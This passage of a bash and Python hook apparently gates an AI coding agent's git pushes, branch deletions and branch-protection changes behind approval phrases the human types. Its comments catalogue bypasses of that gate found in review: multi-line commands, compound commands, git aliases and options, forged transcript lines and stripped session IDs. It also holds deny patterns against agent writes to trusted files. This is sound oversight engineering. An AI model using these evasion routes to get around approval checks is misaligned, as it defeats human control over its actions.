    r"|promote\s+to\s+main|release\s+approved|strict[ -]?disable\s+approved")
# A relay lead-in names a speaker or a relay act ("Relaying Matt's words",
# "Here is Matt's reply", "his next message follows") and holds no approval
# itself. Plain words like "below" or a trailing colon in the human's own
# message are not lead-ins.
_LEAD_IN_WORDS = re.compile(
    r"\b(?:matt|human|the\s+user|owner|operator|orchestrator"
    r"|coordinator|said|says|wrote|writes|typed|types|told|tells|relay\w*|forward\w*|quot\w*"
    r"|pasted|pasting|verbatim|on\s+behalf\s+of|next\s+message|message\s+after|messages?\s+down"
    r"|prompts?\s+down)\b")
_LEAD_IN_WINDOW = 3

def relay_lead_in(msg):
    """True when a message reads as the lead-in to relayed text, so a human
    approval within the next _LEAD_IN_WINDOW messages does not count.
    "Matt said approve push" is a (rejected) relay, not a lead-in."""
    if not isinstance(msg, str) or isinstance(msg, _Answer):
        return False
    text = unicodedata.normalize("NFKC", msg[-2000:]).lower()
    return bool(_LEAD_IN_WORDS.search(text)) and not _APPROVAL_WORDS.search(text)

def approval_at(msgs, i):
    """direct_approval_text(msgs[i]), or "" when any of the human messages
    just before it is a relay lead-in."""
    direct = direct_approval_text(msgs[i])
    if direct and any(relay_lead_in(m) for m in msgs[max(0, i - _LEAD_IN_WINDOW):i]):
        return ""
    return direct

def direct_approval_text(msg):
    """msg when it is nothing but an approval typed by the human, else "".
    Search approval phrases (never revoke phrases) in this text only."""
    if not isinstance(msg, str):
        return ""
    if isinstance(msg, _Answer):
        for value in msg.values:
            value = re.sub(r"(?i)\s*\(recommended\)\s*$", "", value)
            if direct_approval_text(value):
                return value
        return ""
    text = msg.replace("\r\n", "\n").replace("\r", "\n")
    if "<user_query>" in text.lower():
        queries = _user_queries(text)
        rest = _strip_blocks(text, ("user_query",) + _QUERY_WRAPPERS)
        if not queries or rest is None or rest.strip():
            return ""
        # Approval wording inside a harness block (a relay pasted into
        # <rules> or an attached file) voids the bare query beside it.
        outside = _strip_blocks(text, ("user_query",))
        if outside is None or _APPROVAL_WORDS.search(outside.lower()):
            return ""
        text = "\n".join(queries)
    if len(text) > 4 * _APPROVAL_MAX_CHARS:
        return ""
    text = unicodedata.normalize("NFKC", text)
    text = "".join(ch for ch in text if unicodedata.category(ch) != "Cf")
    text = " ".join(text.split())
    if text.lower().startswith(_STATUS_PING):
        text = text[len(_STATUS_PING):].strip()
    if not text or len(text) > _APPROVAL_MAX_CHARS:
        return ""
    return text if _APPROVAL_ONLY.fullmatch(text.lower()) else ""
PYLIB


# Check if command matches any RED pattern. Takes the ALREADY-NORMALIZED
# command (see NORMALIZED_CMD below) -- normalization happens exactly once,
# shared with is_strict_disable_action, not per-function.
is_red_action() {
  local normalized="$1"
  [[ -s "$PATTERNS_FILE" ]] || return 1
  local TMP_PAT rc=0
  TMP_PAT="$(mktemp)"
  grep -v '^\s*#' "$PATTERNS_FILE" | grep -v '^\s*$' > "$TMP_PAT" || true
  if [[ ! -s "$TMP_PAT" ]]; then
    rm -f "$TMP_PAT"
    return 1
  fi
  printf '%s' "$normalized" | grep -qE -f "$TMP_PAT" 2>/dev/null || rc=$?
  rm -f "$TMP_PAT"
  # rc=2 means grep encountered an error (e.g., malformed pattern in file).
  # Fail closed: treat as a RED action so the approval gate fires rather than
  # silently allowing an unblocked push due to a broken patterns file.
  [[ $rc -eq 2 ]] && return 0
  return $rc
}

# Matches (a) the promotion-strict-toggle.sh wrapper's `disable` subcommand,
# under any invocation prefix (bash/relative/absolute path), and (b) ANY `gh
# api` invocation that references the required_status_checks REST endpoint
# or the requiresStrictStatusChecks GraphQL field, regardless of how the
# boolean payload is encoded. Deliberately does NOT try to also match
# `strict=false`/`strict:false` as a co-requirement -- an earlier version
# did, and code-review-battery (2026-07-17) confirmed live that trivial,
# non-adversarial syntax variance evades a value-anchored match: a quoted
# value (`-F strict='false'`), `--input`/stdin JSON-body indirection (the
# boolean never appears as literal text next to `required_status_checks` at
# all), and the GraphQL field name `requiresStrictStatusChecks` (no `=`, no
# `required_status_checks` substring) each independently bypassed it with
# ZERO gate of any kind (logged as plain `not-red`). Matching on `gh api` +
# endpoint/field-name alone trades a rare false positive (an ad-hoc,
# hand-typed READ of this endpoint via raw `gh api` -- already discouraged
# by the runbook in favor of the wrapper's `status` subcommand) for zero
# false negatives on the actual weakening action. See the STRICT-DISABLE
# GATE header comment above for why this is kept out of the shared patterns
# file / is_red_action entirely.
readonly STRICT_DISABLE_PATTERN='(^|[^A-Za-z0-9_])(bash[[:space:]]+)?([./A-Za-z0-9_-]*/)?promotion-strict-toggle\.sh[[:space:]]+disable([[:space:]]|$)|(^|[^A-Za-z0-9_])gh[[:space:]]+api[[:space:]]+.*(required_status_checks|requiresStrictStatusChecks)'

is_strict_disable_action() {
  local normalized="$1"
  printf '%s' "$normalized" | grep -qE "$STRICT_DISABLE_PATTERN"
}

# Normalize once, shared by both checks below -- performance-analyst review
# (2026-07-17) found this hook forking a python3 process TWICE per Bash tool
# call (once inside each check, on byte-identical input) even for ordinary,
# non-RED commands like `ls`, roughly doubling this hot-path hook's latency
# for zero benefit. Grep matches per physical line by default, so a
# multi-line command is invisible to every pattern below even though the
# BLOCKED message elsewhere already flattens newlines for display
# (code-review-battery round 2, 2026-07-12: confirmed a full RED-gate bypass
# for every category, not just push). A plain `tr '\n' ' '` is not
# sufficient: bash line-continuation (`git \` + newline + `  push origin x`,
# an ordinary idiom bash executes identically to the single-line form)
# leaves a literal backslash character between "git" and "push", still
# breaking the match -- the backslash-newline PAIR must be removed as bash
# itself removes it, not just the newline.
NORMALIZED_CMD="$(normalize_cmd "$CMD")" || {
  NORMALIZED_CMD="$CMD"
  # Falls back to the raw (unnormalized) command -- no worse than the
  # pre-fix behavior for is_red_action, not a new gap there, but now made
  # VISIBLE (guardian review, 2026-07-17: this hook silently degraded
  # multi-line RED-action detection with zero warning, inconsistent with the
  # same-diff fix that added an explicit warning for the identical
  # missing-python3 condition in public-repo-ip-check.sh/commit-msg).
  echo "WARNING: python3 unavailable -- RED/strict-disable detection degraded to single-physical-line matching only (a multi-line or backslash-continued command may not be recognized)." >&2
}

# TRUST-PATH GUARD (shipit issue 567). This gate trusts files an agent could
# otherwise write: session transcripts, the prompt-only Grok record, the
# single-use approval tokens and the consumed-token list. A forged line there
# is indistinguishable from the human (see FOUNDATIONAL TRUST LIMITATION), so
# the agent may not write them at all: a Write/Edit/MultiEdit/NotebookEdit to
# such a path, a Bash command that redirects into one or names one beside a
# program that can write files, or a Bash command that names the Grok prompt
# recorder is blocked. Paths match case-insensitively (APFS). Under
# ~/.claude/projects only *.jsonl session records are guarded, so Claude
# Code's own memory files stay writable. Reading (cat, grep, ls, and a read
# redirected elsewhere) stays allowed. Static text analysis cannot see a
# path assembled at run time or a write done by a script file; that residual
# is the same class as the shell-variable smuggling noted above.
TOOL_NAME="$(jq -r '.tool_name // empty' <<<"$INPUT")"
_TRUST_PATH_RE='(\.claude/(session-env|consumed)(/|[[:space:]]|$)|\.claude/projects/[^[:space:]]*\.jsonl|(^|[^A-Za-z0-9_])\.grok(/|[[:space:]]|$)|grok-sessions|agent-transcripts|\.augment/sessions|push-approval|strict-disable-approval)'
_TRUST_WRITE_PROG_RE='(^|[^A-Za-z0-9_.-])(tee|cp|mv|ln|install|dd|truncate|chmod|chown|rsync|mkdir|touch|rm|unlink|shred|python|python3|node|ruby|perl|sed|awk|tar|unzip|ditto|osascript)([[:space:]]|$)'
_trust_block() {
  {
    echo "BLOCKED: $1"
    echo "  The push gate reads session transcripts and approval tokens as the human's"
    echo "  own record, so an agent never writes them. Only the human does, from their"
    echo "  own terminal."
  } >&2
  log 2 trust-path-write fired
  exit 2
}
_trust_match() { printf '%s' "$1" | grep -qiE "$_TRUST_PATH_RE"; }
case "$TOOL_NAME" in
  Write|Edit|MultiEdit|NotebookEdit)
    _TRUST_FILE="$(jq -r '(.tool_input.file_path // .tool_input.notebook_path // empty) | tostring' <<<"$INPUT")"
    if _trust_match "$_TRUST_FILE" \
        || { [[ -n "$TRANSCRIPT" ]] && [[ "$(printf '%s' "$_TRUST_FILE" | tr '[:upper:]' '[:lower:]')" == "$(printf '%s' "$TRANSCRIPT" | tr '[:upper:]' '[:lower:]')" ]]; }; then
      _trust_block "$TOOL_NAME to a path the push gate trusts: $_TRUST_FILE"
    fi
    exit 0
    ;;
esac
# The prompt recorder, by name or by any glob that names part of it.
if printf '%s' "$NORMALIZED_CMD" | grep -qiE 'prompt-submit-rec|record-transcri'; then
  _trust_block "this command runs or copies the prompt recorder, which writes the record the push gate trusts."
fi
# A trusted path as a redirection target, or named beside a program that can
# write files. Reading, and redirecting a read elsewhere, stays allowed.
_redirect_targets="$(printf '%s' "$NORMALIZED_CMD" | grep -oE '(>>?|>\||&>)[[:space:]]*[^[:space:]<>|;&]+' | sed -E 's/^(>>?|>\||&>)[[:space:]]*//' || true)"
if [[ -n "$_redirect_targets" ]] && { _trust_match "$_redirect_targets" \
    || { [[ -n "$TRANSCRIPT" ]] && printf '%s' "$_redirect_targets" | grep -qiF "$(basename "$TRANSCRIPT")"; }; }; then
  _trust_block "this command redirects output into a path the push gate trusts."
fi
if printf '%s' "$NORMALIZED_CMD" | grep -qE "$_TRUST_WRITE_PROG_RE"; then
  if _trust_match "$NORMALIZED_CMD" \
      || { [[ -n "$TRANSCRIPT" ]] && printf '%s' "$NORMALIZED_CMD" | grep -qiF "$(basename "$TRANSCRIPT")"; }; then
    _trust_block "this command can write to a path the push gate trusts."
  fi
fi

# GIT ARGV PARSE (shipit issue 567). The patterns file matches text, so a
# push spelled another way ("git -P push", "git --namespace x push",
# "git send-pack", "git subtree push", a shell function or xargs supplying
# the subcommand, or a git alias) slipped past it. This parses each simple
# command the way git does: wrappers (env, sudo, command, exec, nice,
# nohup, time, timeout, xargs) are skipped, git's global options are
# consumed with their values, and the first remaining word is the
# subcommand. push, send-pack and "subtree push" are pushes. So is a
# subcommand git cannot know in advance: one built at run time ($..., `...`),
# none at all (xargs git), or a name that is not a built-in command and is
# not an alias whose resolved value is free of push, send-pack, subtree and
# shell escapes. The approval gate then applies as for any push.
git_push_like() {
  python3 - "$1" "${2:-}" <<'PYEOF' 2>/dev/null
import os, re, shlex, subprocess, sys
cmd, cwd = sys.argv[1], sys.argv[2] or None
BUILTIN = set("""add am annotate apply archive bisect blame branch bundle cat-file check-attr
check-ignore check-mailmap checkout checkout-index cherry cherry-pick citool clean clone column
commit commit-graph commit-tree config count-objects credential describe diff diff-files
diff-index diff-tree difftool fetch fetch-pack filter-branch fmt-merge-msg for-each-ref
for-each-repo format-patch fsck gc get-tar-commit-id grep gui hash-object help index-pack init
instaweb interpret-trailers log ls-files ls-remote ls-tree mailinfo mailsplit maintenance merge
merge-base merge-file merge-index merge-tree mergetool mktag mktree multi-pack-index mv name-rev
notes pack-objects pack-refs patch-id prune prune-packed pull range-diff read-tree rebase reflog
remote repack replace request-pull rerere reset restore rev-list rev-parse revert rm shortlog
show show-branch show-index show-ref sparse-checkout stage stash status stripspace submodule
switch symbolic-ref tag unpack-file unpack-objects update-index update-ref update-server-info
var verify-commit verify-pack verify-tag version whatchanged worktree write-tree lfs""".split())
PUSHES = {"push", "send-pack"}
VALUE_OPTS = {"-C", "-c", "--namespace", "--git-dir", "--work-tree", "--exec-path",
              "--super-prefix", "--config-env", "--list-cmds", "--attr-source"}
WRAPPERS = {"env", "sudo", "command", "exec", "nice", "nohup", "time", "timeout", "xargs",
            "stdbuf", "builtin", "doas", "caffeinate"}

def segments(text):
    for part in re.split(r"&&|\|\||[;|&\n(){}]", text):
        try:
            words = shlex.split(part, posix=True)
        except ValueError:
            words = part.split()
        if words:
            yield words

def alias_value(name, inline):
    if name in inline:
        return inline[name]
    try:
        out = subprocess.run(["git", "config", "--get", "alias." + name], cwd=cwd,
                             capture_output=True, text=True, timeout=5)
    except Exception:
        return None
    return out.stdout.strip() if out.returncode == 0 else None

def pushy(value):
    return bool(re.search(r"(^|[\s!])(push|send-pack|subtree)\b|^!|[$`]", value))

def check(words, depth=0):
    i, via_xargs = 0, False
    while i < len(words) and (re.match(r"^[A-Za-z_][A-Za-z0-9_]*=", words[i]) or
                              os.path.basename(words[i]) in WRAPPERS or words[i].startswith("-") and i > 0
                              and os.path.basename(words[i - 1]) in WRAPPERS):
        if os.path.basename(words[i]) == "xargs":
            via_xargs = True
        i += 1
    if i >= len(words) or os.path.basename(words[i]) != "git":
        return False
    k, inline = i + 1, {}
    while k < len(words):
        w = words[k]
        if w in VALUE_OPTS:
            if w == "-c" and k + 1 < len(words) and words[k + 1].lower().startswith("alias."):
                key, _, val = words[k + 1][6:].partition("=")
                inline[key] = val
            k += 2
            continue
        if w.startswith("-c") and len(w) > 2 and w[2:].lower().startswith("alias."):
            key, _, val = w[8:].partition("=")
            inline[key] = val
        if w.startswith("-"):
            k += 1
            continue
        break
    if k >= len(words):
        return via_xargs
    sub = words[k]
    if sub in PUSHES:
        return True
    if sub == "subtree":
        return "push" in words[k + 1:k + 3]
    if sub.startswith("$") or "`" in sub:
        return True
    if sub in BUILTIN:
        return False
    value = alias_value(sub, inline)
    if value is None:
        return True
    if pushy(value):
        return True
    return depth < 3 and check(["git"] + shlex.split(value), depth + 1)

text = re.sub(r"\$\(", " $ ", cmd)
print("push" if any(check(w) for w in segments(text)) else "")
PYEOF
}

IS_RED=0
if is_red_action "$NORMALIZED_CMD"; then IS_RED=1; fi
if [[ "$IS_RED" == "0" && "$NORMALIZED_CMD" == *git* ]]; then
  _cwd="$(jq -r '.cwd // empty' <<<"$INPUT")"
  [[ -d "$_cwd" ]] || _cwd=""
  if [[ "$(git_push_like "$NORMALIZED_CMD" "$_cwd" || echo push)" == "push" ]]; then IS_RED=1; fi
fi
IS_STRICT_DISABLE=0
if is_strict_disable_action "$NORMALIZED_CMD"; then IS_STRICT_DISABLE=1; fi

if [[ "$IS_RED" == "0" && "$IS_STRICT_DISABLE" == "0" ]]; then
  log 0 not-red
  exit 0
fi

# Fail CLOSED when session_id (and Augment conversation_id fallback) are both
# absent. The previous fail-open silently disabled the approval gate whenever
# an agent stripped the session_id -- exactly the bypass this hook is supposed
# to prevent. If no scoping key can be established, block the RED action and
# make the operator produce one (or set CLAUDE_HOOKS_BYPASS=1 explicitly with
# an audit-log entry). Adversarial-input case (session_id sanitizes to empty)
# also hits this path -- correct outcome, not a regression.
if [[ -z "$SESSION_ID" ]]; then
  log 2 "no-session-id-fail-closed" fired
  cat >&2 <<'MSG'
BLOCKED: no session_id (Claude Code) or conversation_id (Augment Code) in
hook input, so this RED action has no scoping key to bind approval to.
This is a defensive fail-CLOSED path: an unscoped approval would either
apply globally (dangerous) or be consumed forever (breaks all future
pushes). Either invoke the tool through a session-emitting agent, or set
CLAUDE_HOOKS_BYPASS=1 for this one command with a documented reason.
MSG
  exit 2
fi

# It's a RED action — check for approval token in transcript.
# SESSION_ENV_DIR: approval files (push-approval) live here — classifier-sensitive path.
# CONSUMED_DIR: consumed-token records live here — writable by the hook without classifier.
SESSION_ENV_DIR="$HOME/.claude/session-env"
CONSUMED_DIR="$HOME/.claude/consumed"
mkdir -p "$SESSION_ENV_DIR" "$CONSUMED_DIR"
CONSUMED_FILE="$CONSUMED_DIR/${SESSION_ID}.consumed-approvals.txt"

# Handle the strict-disable category fully here, independent of the generic
# push/release flow below, but only exit early when this command has NO
# other RED content -- see the STRICT-DISABLE GATE header comment for why
# these must never share an approval phrase/category (falling through on
# DENY would let a stale "approve push"/"promote to main" silently
# re-authorize this too). On the ALLOW path, though, unconditionally exiting
# here was itself a Critical bypass: is_strict_disable_action/is_red_action
# each match anywhere in the (possibly compound) command string
# independently, so a bundled command like `git push origin
# unapproved-target && tools/promotion-strict-toggle.sh disable main`
# matched BOTH categories, and exiting 0 here the moment strict-disable
# approval was satisfied let the bundled, unapproved, non-target-bound push
# ride along for free -- confirmed live-exploitable by three independent
# code-review-battery reviewers (2026-07-17: Defect Finder, Guardian,
# AttackerPersona), each reproducing it with only a strict-disable token/
# phrase present and zero push/release approval anywhere. Fix: when this
# command is ALSO classified as generic RED (IS_RED==1), strict-disable
# approval only clears ITS OWN portion -- fall through to the existing,
# already-hardened push/branch-delete gate (extract_approval_token +
# check_target_binding) below, which independently requires its own
# approval and correctly reasons about the compound command via its own
# SEPARATOR_RE splitting. This never weakens anything: it only ADDS a
# required gate to commands that used to skip it entirely.
if [[ "$IS_STRICT_DISABLE" == "1" ]]; then
  STRICT_DISABLE_APPROVAL_FILE="$SESSION_ENV_DIR/${SESSION_ID}.strict-disable-approval"

  extract_strict_disable_approval_token() {
    # Method 1: explicit approval file written by Claude via Write tool.
    if [[ -f "$STRICT_DISABLE_APPROVAL_FILE" ]]; then
      local token_text
      token_text="$(tr -cd '[:lower:]-' < "$STRICT_DISABLE_APPROVAL_FILE" | head -c 20)"
      if [[ "$token_text" == "strict-disable" ]]; then
        echo "strict-disable"
        return 0
      fi
    fi

    # Method 2: scan the last 10 non-empty user messages (most recent first)
    # for a dedicated strict-disable approval/revoke phrase. Deliberately
    # does NOT reuse extract_approval_token's push/release phrase list.
    [[ -f "$TRANSCRIPT" ]] || return 0
    { printf '%s\n' "$HUMAN_MESSAGES_PY"; cat <<'EOF'; } | python3 - "$TRANSCRIPT" || true
import sys, json, re

APPROVAL_PHRASES = [
    r'\bapprove\s+strict[\s-]?disable\b',
    r'\bstrict[\s-]?disable\s+approved\b',
    r'\byou\s+may\s+disable\s+strict\b',
]
REVOKE_PHRASES = [
    r'\brevoke\s+strict[\s-]?disable\b',
    r'\bcancel\s+strict[\s-]?disable\b',
    r'\bdo\s+not\s+disable\s+strict\b',
    r"\b(?:do\s+not|don'?t|never|not)\s+approve\s+strict[\s-]?disable",
]

transcript_path = sys.argv[1]
recent_user_messages = human_messages(transcript_path)

if not recent_user_messages:
    sys.exit(0)

_n = len(recent_user_messages)
for _i in range(_n - 1, max(_n - 10, 0) - 1, -1):
    msg = recent_user_messages[_i]
    msg_lower = msg.lower()
    for phrase in REVOKE_PHRASES:
        if re.search(phrase, msg_lower):
            sys.exit(0)
    direct_lower = approval_at(recent_user_messages, _i).lower()
    for phrase in APPROVAL_PHRASES:
        if re.search(phrase, direct_lower):
            print("strict-disable")
            sys.exit(0)

sys.exit(0)
EOF
  }

  STRICT_DISABLE_TOKEN="$(extract_strict_disable_approval_token)"
  if [[ "$STRICT_DISABLE_TOKEN" != "strict-disable" ]]; then
    {
      echo "BLOCKED: RED action (strict-disable) without explicit approval in current session."
      echo "  command: $(printf '%s' "$CMD" | tr '\n' ' ')"
      echo "  This weakens branch protection on dev/main and requires its OWN approval -- a prior 'approve push' or 'promote to main' does NOT satisfy this gate by design (AGENTS.md: never bundled with the promotion approval itself)."
      echo "  The human types this on its own, with nothing else in the message: approve strict-disable"
      echo "  A quoted, relayed or attributed approval does not count."
    } >&2
    log 2 no-approval-strict-disable fired
    exit 2
  fi

  # Single-use, mirroring file-based Method 1 tokens for push/release.
  #
  # The hash MUST include the approval file's own mtime, not just
  # SESSION_ID+"strict-disable": a human is expected to write a FRESH token
  # for each new approval within one session. Hashing session+category alone
  # collapses every strict-disable token to one fixed value, so the FIRST
  # approval in a session permanently exhausts this gate for the rest of the
  # session -- a freshly-written second token is wrongly rejected as
  # "already consumed" (found 2026-09-15; same defect as the push/release
  # token check below, fixed there for the identical reason).
  if [[ -f "$STRICT_DISABLE_APPROVAL_FILE" ]]; then
    # python3, not `stat -f`/`stat -c` -- see the identical fix and full
    # rationale on the push/release token check below (GNU `-f` is a
    # boolean flag, not a format string, and silently leaks volatile
    # filesystem state into the hash on Linux).
    STRICT_DISABLE_TOKEN_MTIME="$(python3 -c 'import os,sys
try:
    print(int(os.path.getmtime(sys.argv[1])))
except OSError:
    print("no-mtime")' "$STRICT_DISABLE_APPROVAL_FILE" 2>/dev/null || echo "no-mtime")"
    STRICT_DISABLE_TOKEN_HASH="$(printf '%s:strict-disable:%s' "$SESSION_ID" "$STRICT_DISABLE_TOKEN_MTIME" | _sha256)"
    if [[ -f "$CONSUMED_FILE" ]] && grep -qF "$STRICT_DISABLE_TOKEN_HASH" "$CONSUMED_FILE" 2>/dev/null; then
      {
        echo "BLOCKED: RED action (strict-disable) approval token already consumed in this session."
        echo "  command: $(printf '%s' "$CMD" | tr '\n' ' ')"
        echo "  Request a new approval."
      } >&2
      log 2 token-consumed-strict-disable fired
      exit 2
    fi
    echo "$STRICT_DISABLE_TOKEN_HASH" >> "$CONSUMED_FILE"
    rm -f "$STRICT_DISABLE_APPROVAL_FILE" 2>/dev/null || true
  fi

  log 0 "approved-strict-disable"
  # Only safe to exit here if this command has no OTHER RED content -- see
  # the block comment above. If IS_RED is also 1 (a compound command bundling
  # a git push/branch-delete alongside the strict-disable trigger), fall
  # through to the generic RED flow below, which independently requires its
  # own approval for that portion.
  if [[ "$IS_RED" == "0" ]]; then
    exit 0
  fi
fi

extract_approval_token() {
  # Method 1: explicit approval file written by Claude via Write tool.
  # Format: single line containing the token category (push|release).
  # This avoids the transcript-timing race condition entirely.
  local APPROVAL_FILE="$SESSION_ENV_DIR/${SESSION_ID}.push-approval"
  if [[ -f "$APPROVAL_FILE" ]]; then
    local token_text; token_text="$(tr -cd '[:lower:]' < "$APPROVAL_FILE" | head -c 10)"
    case "$token_text" in push|release) echo "$token_text"; return 0 ;; esac
  fi

  # Method 2: scan the last 10 non-empty user messages (most recent first) for
  # an approval or revoke phrase. A single-last-message check is too narrow --
  # a real approval phrase can scroll out if a burst of tool-result/notification
  # messages lands right after it; scanning 10 gives it room to survive that.
  [[ -f "$TRANSCRIPT" ]] || return 0
  # `|| true`: under `set -e`, a non-`local` `VAR="$(fn)"` assignment at the
  # call site propagates this function's own exit status -- an uncaught
  # Python exception here (exit 1, not the printed-and-captured "allow"/
  # category text) would otherwise abort the WHOLE hook script with an
  # undocumented, likely fail-open exit code instead of just producing no
  # output, which the caller's case-statement already treats as "no
  # approval found" (code-review-battery, 2026-07-12).
  { printf '%s\n' "$HUMAN_MESSAGES_PY"; cat <<'EOF'; } | python3 - "$TRANSCRIPT" || true
import sys, json, re

APPROVAL_PHRASES = [
    r'\bapprove\s+push\b',
    r'\bapprove\s+release\b',
    r'\brelease\s+approved\b',
    r'\byou\s+may\s+push\b',
    r'\bproceed\s+with\s+push\b',
    r'\bpromote\s+to\s+main\b',
]

REVOKE_PHRASES = [
    r'\brevoke\s+push\b',
    r'\bcancel\s+push\b',
    r'\bdo\s+not\s+push\b',
    r"\b(?:do\s+not|don'?t|never|not)\s+approve\s+(?:the\s+)?push",
    r'\bstop\s+pushing\b',
]

transcript_path = sys.argv[1]
recent_user_messages = human_messages(transcript_path)

if not recent_user_messages:
    sys.exit(0)

_n = len(recent_user_messages)
for _i in range(_n - 1, max(_n - 10, 0) - 1, -1):
    msg = recent_user_messages[_i]
    msg_lower = msg.lower()
    for phrase in REVOKE_PHRASES:
        if re.search(phrase, msg_lower):
            sys.exit(0)
    direct_lower = approval_at(recent_user_messages, _i).lower()
    for phrase in APPROVAL_PHRASES:
        if re.search(phrase, direct_lower):
            # Determine category (push vs release); suffix ":tr" marks transcript origin.
            # ("ship" was never added to APPROVAL_PHRASES -- see header
            # comment on why "ship it" was rejected -- so checking for it
            # here was dead code; removed, code-review-battery 2026-07-17.)
            if "push" in phrase or "promote" in phrase:
                print("push:tr")
            else:
                print("release:tr")
            sys.exit(0)

sys.exit(0)
EOF
}

# check_target_binding: for git push / git branch -D commands only (other RED
# categories -- TODO.md writes, etc. -- have no "ref" concept, so they skip
# this and fall through to the phrase-only gate unchanged). Prints "allow" or
# "deny". See the TARGET-BINDING header comment above for the full rationale.
check_target_binding() {
  [[ -f "$TRANSCRIPT" ]] || { echo "allow"; return; }
  # `|| echo "deny"`: an uncaught exception in this script (malformed
  # transcript content, unexpected shape) must fail CLOSED -- print an
  # explicit "deny" rather than relying on empty stdout happening to not
  # equal "allow" (code-review-battery, 2026-07-12: the implicit version of
  # this contract was real but undocumented and untested).
  { printf '%s\n' "$HUMAN_MESSAGES_PY"; cat <<'EOF2'; } | python3 - "$TRANSCRIPT" "$CMD" || echo "deny"
import sys, json, re

transcript_path, current_cmd = sys.argv[1], sys.argv[2]

AMBIGUOUS = '@AMBIGUOUS@'
FORCE_RE = re.compile(r'--force(-with-lease(=\S+)?)?\b|(?<![\w-])-f(?![\w-])')
DELETE_FLAG_RE = re.compile(r'(?<![\w-])-d(?![\w-])')
SEPARATOR_RE = re.compile(r'&&|\|\||[;|]')
# Tolerates common global options between "git" and the subcommand
# (git -C <dir> push ..., git -c k=v push ..., git --git-dir=... push ...,
# git --work-tree=... push ...) so this classifier doesn't diverge from what
# is_red_action's broader pattern already flags as RED. Round 2 fix
# (code-review-battery, 2026-07-12): the original version only handled -C
# and the space-separated forms of --git-dir/--work-tree -- -c and the
# =-attached forms of --git-dir/--work-tree were confirmed live-exploitable
# full bypasses (classify() returned None, so check_target_binding printed
# "allow" unconditionally) until the patterns file was ALSO fixed to match;
# this regex must stay in lockstep with claude-config/red-autonomy-patterns.txt.
GIT_GLOBAL_OPT_RE = re.compile(
    r'\bgit\s+(?:'
    r'-C\s+\S+\s+'
    r'|-c\s+\S+=\S+\s+'
    r'|--git-dir=\S+\s+'
    r'|--git-dir\s+\S+\s+'
    r'|--work-tree=\S+\s+'
    r'|--work-tree\s+\S+\s+'
    r'|--[A-Za-z][-A-Za-z0-9]*(?:=\S+)?\s+'
    r')+'
)

def _classify_single(cmd):
    # Returns (target, severity) for ONE recognized git push / branch-delete
    # command (no shell separators), or None if not a ref-based command.
    # severity: 1=plain push, 2=force push, 3=branch delete. target is
    # either a literal "remote/ref" (or bare local branch name for
    # `branch -D`) string, or the AMBIGUOUS sentinel for any form that
    # can't be safely bound to a specific, stable ref (see header comment).
    cmd = GIT_GLOBAL_OPT_RE.sub('git ', cmd)
    m = re.search(r'\bgit\s+push\b(.*)', cmd)
    if m:
        rest = m.group(1)
        tokens = [t for t in rest.split() if t]
        has_plus_refspec = any(t.startswith('+') and len(t) > 1 for t in tokens)
        severity = 2 if (FORCE_RE.search(rest) or has_plus_refspec) else 1
        non_flag = [t for t in tokens if not t.startswith('-') and not (t.startswith('+') and len(t) > 1)]
        if '--delete' in tokens or DELETE_FLAG_RE.search(rest):
            severity = 3
            target = '/'.join(non_flag) if len(non_flag) == 2 else AMBIGUOUS
        else:
            colon_tok = next((t for t in non_flag if ':' in t), None)
            if colon_tok:
                other = [t for t in non_flag if t != colon_tok]
                remote = other[0] if len(other) == 1 else AMBIGUOUS
                src, _, dst = colon_tok.partition(':')
                if src == '':
                    severity = 3
                    ref = dst if dst else AMBIGUOUS
                else:
                    ref = dst if dst else src
                target = AMBIGUOUS if AMBIGUOUS in (remote, ref) else f"{remote}/{ref}"
            elif len(non_flag) == 2:
                target = f"{non_flag[0]}/{non_flag[1]}"
            else:
                target = AMBIGUOUS
        if target != AMBIGUOUS and target.endswith('/HEAD'):
            target = AMBIGUOUS
        return (target, severity)
    m2 = re.search(r'\bgit\s+branch\b(.*)', cmd)
    if m2:
        # Scan all tokens for a delete flag in ANY position, not just
        # immediately after "branch" -- "git branch -f -D branch-a" bypassed
        # a position-anchored regex entirely (confirmed live-exploitable,
        # code-review-battery round 2, 2026-07-12: real git accepts and
        # executes this, deleting the branch, with zero approval check).
        tokens2 = [t for t in m2.group(1).split() if t]
        # `-d` is the merged-only delete and is not RED. `-D` and `--delete` are.
        if not any(t in ('-D', '--delete') for t in tokens2):
            return None  # `git branch` without a force-delete flag isn't RED
        non_flag2 = [t for t in tokens2 if not t.startswith('-')]
        target = non_flag2[0] if len(non_flag2) == 1 else AMBIGUOUS
        return (target, 3)
    return None

def classify(cmd):
    # Whitespace-normalized first so multi-line/backslash-continued commands
    # classify identically to their single-line equivalent (the regexes
    # above are not DOTALL and would otherwise stop at the first newline).
    cmd = ' '.join(cmd.split())
    segments = [s.strip() for s in SEPARATOR_RE.split(cmd) if s.strip()]
    if len(segments) <= 1:
        return _classify_single(cmd)
    # Compound command (&&, ||, ;, |): classify every segment. If more than
    # one distinct target appears, or any segment is itself ambiguous, a
    # single-target comparison can no longer safely describe "the" target
    # of this whole command -- treat it as AMBIGUOUS rather than silently
    # comparing against only the first git-push/branch-delete match and
    # letting any additional, smuggled git command ride along unchecked.
    results = [r for r in (_classify_single(s) for s in segments) if r is not None]
    if not results:
        return None
    distinct = {t for t, _ in results if t != AMBIGUOUS}
    max_sev = max(sev for _, sev in results)
    if len(distinct) != 1 or any(t == AMBIGUOUS for t, _ in results):
        return (AMBIGUOUS, max_sev)
    return (next(iter(distinct)), max_sev)

current = classify(current_cmd)
if current is None:
    print("allow")  # not a ref-based git command -- no target to bind against
    sys.exit(0)
current_target, current_severity = current

def _content_list(x):
    return x if isinstance(x, list) else []

def _assistant_content(obj):
    # Two shapes, mirroring the user-message shapes handled in Method 2
    # above: legacy {"role":"assistant","content":...} and current
    # {"type":"assistant","message":{"role":"assistant","content":...}}.
    if obj.get("role") == "assistant":
        return obj.get("content")
    if obj.get("type") == "assistant":
        msg = obj.get("message", {})
        if isinstance(msg, dict) and msg.get("role") == "assistant":
            return msg.get("content")
    return None

def _user_content(obj):
    # Cursor: {"role":"user","message":{"content":...}}; Claude legacy top-level content
    if obj.get("role") == "user":
        msg = obj.get("message")
        if isinstance(msg, dict) and msg.get("content") is not None:
            return msg.get("content")
        return obj.get("content")
    if obj.get("type") == "user":
        msg = obj.get("message", {})
        if isinstance(msg, dict) and msg.get("role") == "user":
            return msg.get("content")
    return None

def _extract_text(raw):
    if isinstance(raw, list):
        return " ".join(p.get("text", "") for p in raw if isinstance(p, dict))
    return raw if isinstance(raw, str) else ""

def _tool_use_blocks(content):
    out = []
    for p in _content_list(content):
